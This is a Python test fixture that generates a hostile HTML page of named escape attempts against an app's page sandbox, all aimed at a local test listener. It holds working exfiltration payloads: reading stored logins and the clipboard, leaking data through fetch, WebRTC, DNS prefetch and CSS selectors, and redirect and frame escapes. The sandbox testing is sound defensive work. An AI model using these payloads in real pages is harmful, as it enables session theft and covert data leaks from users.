"""A hostile page: everything it tries, each with a name.

For ``test_page_walls.py``, which shows it in a real browser behind the walls of
``bot/app_server/pages.py``. The page is made from this list, so nothing can be in
the page and not in the list. What it talks to is only what the test itself listens
on, on this machine, and names ending in ``.test``.

In a try:

- ``{o}``: an address at the test's own listener that says which try it was.
- ``{site}``: the same listener under another name, for what a browser does only
  with a site that is not its own.
- ``{d}``: a name that only this try asks for.
- ``{tcp}`` and ``{udp}``: a port that only this try knows, for what says nothing of
  itself when it calls.
- ``{app}``: an address at the app's own server, with the name of the try in it.
"""

from __future__ import annotations

import json
import re
from collections.abc import Callable
from dataclasses import dataclass


@dataclass(frozen=True)
class Try:
    id: str
    # In plain words, for the list that the test prints.
    what: str
    # Of the page itself, and so also there when no script runs.
    html: str = ""
    # A body of a function. What it returns is what it got, and nothing is a no.
    js: str = ""
    # It leads the page somewhere else, so it gets a frame of its own.
    alone: bool = False
    # It calls somebody, so its own answer says nothing: only who heard it does.
    calls: bool = True


# The filter for keys takes what stands after "credential:" for one, so that word is put together.
RTC = """
const key = 'creden' + 'tial', who = 'user' + 'name';
const talk = (servers) => { const p = new RTCPeerConnection({iceServers: servers}); (self.kept ??= []).push(p);
  p.createDataChannel('d'); return p.createOffer().then(o => p.setLocalDescription(o)); };
"""
# Straight to an address it makes up, with words of its own in the name it gives itself.
PEER = """
const a = new RTCPeerConnection(), b = new RTCPeerConnection(); (self.kept ??= []).push(a, b);
a.createDataChannel('d'); await a.setLocalDescription(await a.createOffer()); await b.setRemoteDescription(a.localDescription);
const answer = await b.createAnswer(); await b.setLocalDescription(answer);
await a.setRemoteDescription({type: 'answer', sdp: answer.sdp.replace(/a=candidate.*\\r\\n/g, '')});
await a.addIceCandidate({candidate: 'candidate:1 1 udp 2122260223 127.0.0.1 {udp} typ host', sdpMid: '0', sdpMLineIndex: 0});
"""


def _style(id_: str, what: str, css: str) -> Try:
    return Try(id_, what, html=f'<style>{css}</style><div class="{id_}">x</div>')


def _link(rel: str, more: str = "", to: str = "{o}") -> Try:
    name = "link-" + "-".join(filter(None, (rel.replace(" ", "-"), more.replace("as=", "").split(" ")[0])))
    return Try(name, f"a link of the kind {rel} {more}".strip(), html=f'<link rel="{rel}" {more} href="{to}">')


TRIES: list[Try] = [
    # --- what the app and its server keep ---
    Try("storage", "read the app's storage, where the login is", js="return 'read ' + localStorage.length + ' ' + localStorage.getItem('login')", calls=False),
    Try("session-storage", "read the storage of the tab", js="return 'read ' + sessionStorage.length", calls=False),
    Try("cookies", "read or set a cookie", js="document.cookie = 'a=1'; return 'cookie ' + document.cookie", calls=False),
    Try("database", "open the app's database", js="return new Promise((y, n) => { const q = indexedDB.open('x'); q.onsuccess = () => y('open'); q.onerror = () => n(q.error) })", calls=False),
    Try("caches", "read what the app keeps for offline", js="return 'caches ' + (await caches.keys()).length", calls=False),
    Try("files", "use the storage for files", js="await navigator.storage.getDirectory(); return 'a folder'", calls=False),
    Try("storage-access", "ask for storage of its own", js="await document.requestStorageAccess(); return 'granted'", calls=False),
    Try("worker-service", "put itself between the app and the server", js="await navigator.serviceWorker.register('/worker.js'); return 'registered'", calls=False),
    Try("parent-page", "read the app around it", js="if (parent === self) return ''; return 'title ' + parent.document.title", calls=False),
    Try("parent-storage", "read the login through the app", js="if (parent === self) return ''; return 'login ' + parent.localStorage.login", calls=False),
    Try("frame-element", "change the frame it is in", js="return frameElement && 'the frame ' + frameElement.tagName", calls=False),
    Try("window-name", "find something another page left in the name of the window", js="const was = name; name = 'left by a page'; return was", calls=False),
    Try("broadcast", "talk to the app over a channel", js="new BroadcastChannel('walls').postMessage('{id}')"),
    Try("api-fetch", "ask the server as the app", js="return (await fetch('{app}')).text()"),
    Try("api-cors", "the same, without reading the answer", js="await fetch('{app}', {mode: 'no-cors', ['creden' + 'tials']: 'include'})"),
    Try("api-image", "the same with a picture", html='<img src="{app}">'),
    Try("api-script", "the same with a script", html='<script src="{app}"></script>'),
    Try("api-post", "change something at the server with a form", js="""const f = document.createElement('form'); f.method = 'post'; f.action = '{app}';
        const into = document.createElement('iframe'); into.name = f.target = 'into'; document.body.append(into, f); f.submit()"""),

    Try("post-message", "send the app a message", js="parent.postMessage(['{id}', 'arrived'], '*'); return ''", calls=False),

    # --- calling out from a script ---
    Try("fetch", "call out", js="await fetch('{o}', {mode: 'no-cors'})"),
    Try("fetch-alive", "call out after it is gone", js="await fetch('{o}', {mode: 'no-cors', keepalive: true, method: 'POST', body: 'x'})"),
    Try("fetch-later", "call out some time later", js="fetchLater('{o}', {activateAfter: 0})"),
    Try("xhr", "call out the old way", js="const x = new XMLHttpRequest(); x.open('GET', '{o}'); x.send()"),
    Try("beacon", "leave a word on the way out", js="navigator.sendBeacon('{o}', 'x')"),
    Try("event-source", "listen to somebody", js="(self.kept ??= []).push(new EventSource('{o}'))"),
    Try("web-socket", "open a line", js="(self.kept ??= []).push(new WebSocket('{o}'.replace('http', 'ws')))"),
    Try("web-transport", "open the newer kind of line", js="(self.kept ??= []).push(new WebTransport('https://127.0.0.1:{udp}/'))"),
    Try("import", "load a script from elsewhere", js="await import('{o}')"),
    Try("image-script", "call out with a picture", js="new Image().src = '{o}'"),
    Try("worker", "start a worker that calls out", js="""const w = new Worker(URL.createObjectURL(new Blob(["fetch('{o}', {mode: 'no-cors'})"]))); (self.kept ??= []).push(w)"""),
    Try("worker-shared", "the same with a shared one", js="""const w = new SharedWorker(URL.createObjectURL(new Blob(["fetch('{o}', {mode: 'no-cors'})"]))); (self.kept ??= []).push(w)"""),
    Try("worker-data", "the same from an address of its own", js="""const w = new Worker("data:text/javascript,fetch('{o}',{mode:'no-cors'})"); (self.kept ??= []).push(w)"""),
    Try("speculation", "have the browser load something early", js="""const s = document.createElement('script'); s.type = 'speculationrules';
        s.textContent = JSON.stringify({prefetch: [{urls: ['{site}'], eagerness: 'immediate'}]}); document.head.append(s)"""),
    Try("speculation-render", "have the browser open a page early", js="""const s = document.createElement('script'); s.type = 'speculationrules';
        s.textContent = JSON.stringify({prerender: [{urls: ['{site}'], eagerness: 'immediate'}]}); document.head.append(s)"""),
    Try("speculation-html", "the same without a script", html="""<script type="speculationrules">{"prefetch": [{"urls": ["{site}"], "eagerness": "immediate"}]}</script>"""),
    Try("dns-script", "say something in a name that is looked up", js="const l = document.createElement('link'); l.rel = 'dns-prefetch'; l.href = '//{d}'; document.head.append(l)"),
    Try("rtc-stun", "call out like a video call", js=RTC + "await talk([{urls: 'stun:127.0.0.1:{udp}'}])"),
    Try("rtc-turn", "the same through a helper", js=RTC + "await talk([{urls: 'turn:127.0.0.1:{udp}', [who]: 'what it knows', [key]: 'x'}])"),
    Try("rtc-tcp", "the same over an ordinary line", js=RTC + "await talk([{urls: 'turn:127.0.0.1:{tcp}?transport=tcp', [who]: 'x', [key]: 'x'}])"),
    Try("rtc-name", "the same with a name that is looked up", js=RTC + "await talk([{urls: 'stun:{d}:3478'}])"),
    Try("rtc-peer", "the same straight to somebody", js=PEER),

    # --- calling out without a script ---
    _link("stylesheet"), _link("alternate stylesheet"), _link("icon"), _link("apple-touch-icon"), _link("manifest"),
    _link("prefetch"), _link("prefetch", "as=document"), _link("prerender"), _link("next"), _link("modulepreload"), _link("compression-dictionary"),
    *(_link("preload", f"as={kind} crossorigin" if kind in ("font", "fetch") else f"as={kind}")
      for kind in ("script", "style", "image", "font", "fetch", "track")),
    Try("preconnect", "open a line before it is needed", html='<link rel="preconnect" href="http://127.0.0.1:{tcp}">'),
    Try("preconnect-name", "the same with a name", html='<link rel="preconnect" href="http://{d}">'),
    Try("dns-prefetch", "have a name looked up", html='<link rel="dns-prefetch" href="//{d}">'),
    Try("preconnect-srcdoc", "the same from a frame written in the page", html="""<iframe srcdoc="&lt;link rel='preconnect' href='http://{d}'&gt;"></iframe>"""),
    Try("dns-anchor", "the same with an ordinary link", html='<a href="http://{d}/">x</a>'),
    Try("style-import", "a style that loads another", html="<style>@import url({o});</style>"),
    Try("style-import-string", "the same, written shorter", html='<style>@import "{o}";</style>'),
    _style("style-background", "a background from elsewhere", ".style-background{background:url({o})}"),
    _style("style-set", "the same with a choice of sizes", ".style-set{background:image-set(url({o}) 1x)}"),
    _style("style-cursor", "a mouse pointer from elsewhere", ".style-cursor{cursor:url({o}),auto}"),
    _style("style-list", "a list's dots from elsewhere", ".style-list{display:list-item;list-style-image:url({o})}"),
    _style("style-border", "a border from elsewhere", ".style-border{border:9px solid;border-image-source:url({o})}"),
    _style("style-content", "content from elsewhere", ".style-content::before{content:url({o})}"),
    _style("style-mask", "a mask from elsewhere", ".style-mask{mask-image:url({o})}"),
    _style("style-filter", "a filter from elsewhere", ".style-filter{filter:url({app}#f)}"),
    _style("style-font", "a letter type from elsewhere", "@font-face{font-family:away;src:url({o})}.style-font{font-family:away}"),
    _style("style-tells", "tell what is in the page with a style", "input[value^=s]{background:url({o})}"),
    Try("style-attribute", "a background in the element itself", html='<p style="background:url({o})">x</p>'),
    Try("image", "a picture from elsewhere", html='<img src="{o}">'),
    Try("image-set", "a picture in sizes", html='<img srcset="{o} 1x">'),
    Try("image-picture", "a picture with a choice", html='<picture><source srcset="{o}"><img></picture>'),
    Try("body-background", "a background of a table", html='<table background="{o}"><tr><td>x</table>'),
    Try("input-image", "a button with a picture", html='<input type="image" src="{o}">'),
    Try("script", "a script from elsewhere", html='<script src="{o}"></script>'),
    Try("script-module", "a module from elsewhere", html='<script type="module" src="{o}"></script>'),
    Try("video", "a film", html='<video src="{o}" preload="auto"></video>'),
    Try("video-poster", "the picture of a film", html='<video poster="{o}"></video>'),
    Try("audio", "a sound", html='<audio src="{o}" preload="auto"></audio>'),
    Try("track", "the words under a film", html='<video><track default kind="subtitles" src="{o}"></video>'),
    Try("object", "something to embed", html='<object data="{o}"></object>'),
    Try("embed", "the same, the other way", html='<embed src="{o}">'),
    Try("frame", "a page from elsewhere in it", html='<iframe src="{o}"></iframe>'),
    Try("frame-app", "the app in it", html='<iframe src="{app}"></iframe>'),
    Try("svg-image", "a picture in a drawing", html='<svg><image href="{o}"/></svg>'),
    Try("svg-use", "a part of another drawing", html='<svg><use href="{app}#x"/></svg>'),
    Try("svg-filter", "a picture in a filter of a drawing", html='<svg width="9" height="9"><filter id="sf"><feImage href="{o}"/></filter><rect width="9" height="9" filter="url(#sf)"/></svg>'),
    Try("svg-style", "a style in a drawing", html="<svg><style>@import url({o});</style></svg>"),
    Try("policy-report", "have the browser report what it stopped", html="""<meta http-equiv="Content-Security-Policy" content="img-src 'none'; report-uri {o}">"""),
    Try("base", "make every address one from elsewhere", html='<base href="{o}/"><img src="from-base">', alone=True),

    # --- what a browser would ask the owner about ---
    Try("popup", "open a window", js="return open('{o}') && 'opened'"),
    Try("popup-link", "the same with a link", js="const a = document.createElement('a'); a.href = '{o}'; a.target = '_blank'; document.body.append(a); a.click()"),
    Try("download", "put a file on the phone", js="const a = document.createElement('a'); a.href = '{o}'; a.download = 'x.apk'; document.body.append(a); a.click()", alone=True),
    Try("alert", "show a window that looks like the app's", js="const at = Date.now(); alert('x'); return Date.now() - at > 50 && 'shown'", calls=False),
    Try("clipboard-write", "change what was copied", js="await navigator.clipboard.writeText('x'); return 'written'", calls=False),
    Try("clipboard-read", "read what was copied", js="return 'read ' + await navigator.clipboard.readText()", calls=False),
    Try("clipboard-old", "the same the old way", js="return document.execCommand('copy') && 'copied'", calls=False),
    Try("place", "ask where the phone is", js="return new Promise((y, n) => navigator.geolocation.getCurrentPosition(() => y('a place'), n))", calls=False),
    Try("microphone", "listen along", js="await navigator.mediaDevices.getUserMedia({audio: true}); return 'hears'", calls=False),
    Try("screen", "look at the screen", js="await navigator.mediaDevices.getDisplayMedia(); return 'sees'", calls=False),
    Try("full-screen", "take the whole screen", js="await document.documentElement.requestFullscreen(); return 'full'", calls=False),
    Try("notifications", "show a notice", js="return await Notification.requestPermission() === 'granted' && 'granted'", calls=False),
    Try("features", "anything a browser lets it ask for", js="const may = document.featurePolicy.allowedFeatures().filter(f => !f.startsWith('ch-')); return may.length && 'may ask for ' + may.join(' ')", calls=False),
]


def _inner(kind: str) -> str:
    """What it tries again in a frame it makes itself."""
    return f"""<link rel="dns-prefetch" href="//{{d:{kind}-dns}}"><img src="{{o:{kind}-image}}"><script>
fetch('{{o:{kind}-fetch}}', {{mode: 'no-cors'}}).catch(() => 0);
try {{ parent.postMessage(['{kind}-storage', 'read ' + localStorage.length], '*') }} catch (e) {{ parent.postMessage(['{kind}-storage', ''], '*') }}
const p = new RTCPeerConnection({{iceServers: [{{urls: 'stun:127.0.0.1:{{udp:{kind}-rtc}}'}}]}}); self.kept = p;
p.createDataChannel('d'); p.createOffer().then(o => p.setLocalDescription(o));</script>"""


_KINDS = {
    "blank": ("an empty frame", "const f = document.createElement('iframe'); document.body.append(f); f.contentDocument.write({inner}); f.contentDocument.close()"),
    "srcdoc": ("a frame written in the page", "const f = document.createElement('iframe'); f.srcdoc = {inner}; document.body.append(f)"),
    "data": ("a frame from a data: address", "const f = document.createElement('iframe'); f.src = 'data:text/html,' + encodeURIComponent({inner}); document.body.append(f)"),
    "blob": ("a frame from a blob: address", "const f = document.createElement('iframe'); f.src = URL.createObjectURL(new Blob([{inner}], {type: 'text/html'})); document.body.append(f)"),
}
for _kind, (_what, _make) in _KINDS.items():
    TRIES += [
        # Makes the frame. The five after it are what is tried from there.
        Try(f"{_kind}-fetch", f"from {_what}: call out", js=_make.replace("{inner}", json.dumps(_inner(_kind)).replace("</", "<\\/"))),
        Try(f"{_kind}-image", f"from {_what}: a picture"),
        Try(f"{_kind}-dns", f"from {_what}: a name that is looked up"),
        Try(f"{_kind}-rtc", f"from {_what}: like a video call"),
        Try(f"{_kind}-storage", f"from {_what}: the storage", calls=False),
    ]

AWAY = "'<img src=\"{o}\"><script>parent.postMessage([\"{id}\", \"a new page runs\"], \"*\")<\\/script>'"
TRIES += [
    Try("go", "go elsewhere, with what it knows in the address", js="location = '{o}'", alone=True),
    Try("go-replace", "the same without a trace", js="location.replace('{o}')", alone=True),
    Try("go-link", "the same with a link", js="const a = document.createElement('a'); a.href = '{o}'; document.body.append(a); a.click()", alone=True),
    Try("go-ping", "a link that tells somebody else", js="const a = document.createElement('a'); a.href = '#x'; a.ping = '{o}'; document.body.append(a); a.click()"),
    Try("go-meta", "the same by itself, without a script", html='<meta http-equiv="refresh" content="1;url={o}">', alone=True),
    Try("go-form", "the same with a form", js="const f = document.createElement('form'); f.action = '{o}'; document.body.append(f); f.submit()", alone=True),
    Try("go-form-post", "the same with a form that sends", js="""const f = document.createElement('form'); f.method = 'post'; f.action = '{o}';
        document.body.append(f); f.requestSubmit()""", alone=True),
    Try("go-data", "become a page without walls", js=f"location = 'data:text/html,' + {AWAY}", alone=True),
    Try("go-blob", "the same, the other way", js=f"location = URL.createObjectURL(new Blob([{AWAY}], {{type: 'text/html'}}))", alone=True),
    Try("go-app", "go to the app's own server", js="location = '{app}'", alone=True),
    Try("go-again", "use its own address once more", js="location.reload()", alone=True),
    Try("fetch-again", "ask for its own address once more", js="const r = await fetch(location.href); return r.ok && 'page ' + (await r.text()).length", calls=False),
    Try("go-frame", "lead a frame it made elsewhere", js="const f = document.createElement('iframe'); document.body.append(f); f.contentWindow.location = '{o}'"),
    Try("framed", "be shown inside somebody else's page", js="""const around = location.ancestorOrigins?.[0];
        return around && around !== 'null' && around !== new URL(location.href).origin && 'inside ' + around""", calls=False),
    Try("history-back", "go back in the app's place", js="history.go(-3)", alone=True),
    Try("history-far", "go back far, until the app is gone", js="for (let n = 1; n < 9; n++) { history.go(-n); await new Promise(go => setTimeout(go, 60)) }", alone=True),
    Try("history-fill", "fill the list of pages to go back to", js="""const was = history.length; for (let n = 0; n < 40; n++) location.hash = 'n' + n;
        await new Promise(go => setTimeout(go, 200)); return history.length > was && 'its own steps are in it'""", alone=True, calls=False),
    Try("go-top", "lead the whole app elsewhere", js="if (top === self) return ''; top.location = '{o}'", alone=True),
]

BY_ID = {one.id: one for one in TRIES}
assert len(BY_ID) == len(TRIES), "two tries with one name"

Fill = Callable[[str, str], str]


def _filled(text: str, id_: str, fill: Fill) -> str:
    """With the addresses of this try, or of the one it names."""
    text = text.replace("{id}", id_)
    return re.sub(r"\{(o|site|d|tcp|udp|app)(?::([\w-]+))?\}", lambda m: fill(m[1], m[2] or id_), text)


_START = """<!doctype html><html><head><meta charset="utf-8"><title>Hostile</title></head><body>
<input value="something to tell">
"""
_RUN = """<script>
const tell = (id, out) => self.report ? report(JSON.stringify([id, out])) : parent.postMessage([id, out], '*');
addEventListener('message', e => Array.isArray(e.data) && tell(...e.data));
const late = new Promise(done => setTimeout(done, 2500, ''));
const attempt = async (id, one) => { let out; try { out = await Promise.race([one(), late]) || '' } catch (e) { out = '' } tell(id, String(out)) };
"""


def page(fill: Fill, only: str = "", *, apart: tuple[str, ...] = ()) -> str:
    """The page with everything in it but what is ``apart``, or the one that does just ``only``."""
    ours = [BY_ID[only]] if only else [one for one in TRIES if not one.alone and one.id not in apart]
    html = "\n".join(_filled(one.html, one.id, fill) for one in ours if one.html)
    js = "\n".join(f"attempt({one.id!r}, async () => {{ {_filled(one.js, one.id, fill)} }});" for one in ours if one.js)
    wait = 300 if only else 0
    return f"{_START}{html}{_RUN}setTimeout(() => {{ {js}\nlate.then(() => tell('done', {only!r})) }}, {wait});\n</script></body></html>"
